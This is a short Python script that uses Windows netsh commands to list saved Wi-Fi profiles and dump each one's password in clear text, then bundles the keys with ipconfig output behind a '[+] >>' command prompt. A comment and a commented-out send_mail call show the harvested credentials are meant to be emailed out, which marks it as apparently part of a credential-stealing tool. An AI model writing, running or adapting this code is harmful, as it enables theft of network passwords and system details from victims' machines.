#!/usr/bin/env python
import subprocess
import re

class wifi():

    def get_wifi_profiles():
        try:
            # Run the netsh command to get the Wi-Fi profiles
            result = subprocess.check_output(["netsh", "wlan", "show", "profiles"], universal_newlines=True)
            return result

        except subprocess.CalledProcessError as e:
            return f"Error: {e}"

    def get_wifi_key():
        try:
            # Run the netsh command to get the Wi-Fi profile information
            result = subprocess.check_output(["netsh", "wlan", "show", "profiles"], universal_newlines=True)
            
            # Use regular expressions to extract profile names
            profile_names = re.findall(r"\s*All User Profile\s*:\s*(.*)", result)

            # Initialize a variable to store the final result
            final_result = ""

            # Loop through each profile and get the key
            for profile_name in profile_names:
                # Run the netsh command to get the key for the profile
                key_result = subprocess.check_output(["netsh", "wlan", "show", "profile", "name=" + profile_name, "key=clear"], universal_newlines=True)
                
                # Use regular expressions to extract the key
                key = re.search(r"\s*Key Content\s*:\s*(.*)", key_result)
                
                # Append the profile name and key to the final result
                if key:
                    final_result += f"Wi-Fi Profile: {profile_name}\nWi-Fi Key: {key.group(1)}\n------------------------\n"

            return final_result

        except subprocess.CalledProcessError as e:
            return f"Error: {e}"

    
# Call the function to get Wi-Fi profile information
wifi_profiles_info = wifi.get_wifi_profiles()

# Call the function to get Wi-Fi key information
wifi_key_info = wifi.get_wifi_key()


# If you want to include the Wi-Fi profiles and key information in the email, you can append them to the result variable
command = input("[+] >> ")
if command.lower() == "wifi":
    command = "ipconfig"
    result = subprocess.check_output(command, shell=True)
    message = f"{wifi_profiles_info}\n\n{result}\n\n{wifi_key_info}"
    print("\n" ,wifi_key_info,"\n====================================================\n", message, "\n====================================================\n", wifi_profiles_info)
    # Call the send_mail function with the updated message
    #send_mail(email, app_password, message)
